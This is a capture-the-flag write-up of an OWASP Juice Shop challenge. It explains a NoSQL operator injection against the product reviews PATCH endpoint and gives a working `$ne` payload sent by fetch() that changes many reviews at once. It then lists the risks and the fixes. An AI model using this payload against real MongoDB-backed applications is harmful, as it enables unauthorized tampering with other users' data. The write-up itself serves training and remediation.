## methodology

### Steps followed
1. Identify the product reviews update endpoint `/rest/products/reviews` as vulnerable to NoSQL injection
2. Find a review ID to target
3. Craft a NoSQL injection payload using `$ne` operator: `{ "id": { "$ne": -1 }, "message": "injected" }`
4. Send a PATCH request with the payload to `/rest/products/reviews`
```javascript
    fetch('https://ctf.juice.cyber.epitest.eu/rest/products/reviews', {
        method: 'PATCH',
        headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ id: { $ne: -1 }, message: 'injected' })
        })
```
5. Multiple reviews are updated instead of just one
6. Challenge is solved when more than one review is modified

### Techniques used
- **NoSQL Injection**
- **MongoDB operator injection**
- **Mass assignment vulnerability**
- **Query selector manipulation**

### Tools used
- Web Browser
- Browser Console (DevTools)
- Fetch API

## vulnerabilities

### Vulnerability type
- **NoSQL Injection**
- **Mass Assignment**
- **Broken Access Control**

### Affected components
- Product reviews update endpoint
- MongoDB query construction
- Input validation layer
- Review ownership verification

### Severity level
- **$$\color{#FFB302}{\text{High}}$$**: Allows unauthorized modification of multiple database records simultaneously, bypassing access controls

## risks

### Business impact
- **Data integrity compromise**: Mass modification of review content
- **Reputation manipulation**: Ability to alter multiple product reviews at once
- **Trust degradation**: Fake or manipulated reviews damage platform credibility

## actions

### Risk mitigation strategies
- Validate all request body parameters
- Reject requests containing MongoDB operators in user input
- Implement strict type checking for id parameters

### Remediation fixes
- Add input validation to reject MongoDB operators
- Add authorization check

### Best security practices
- Never trust user input
- Implement whitelist validation for expected data types
- Reject requests containing MongoDB operators (`$ne`, etc.)
- Use strict type checking
- Implement proper authorization checks
- Regular security code reviews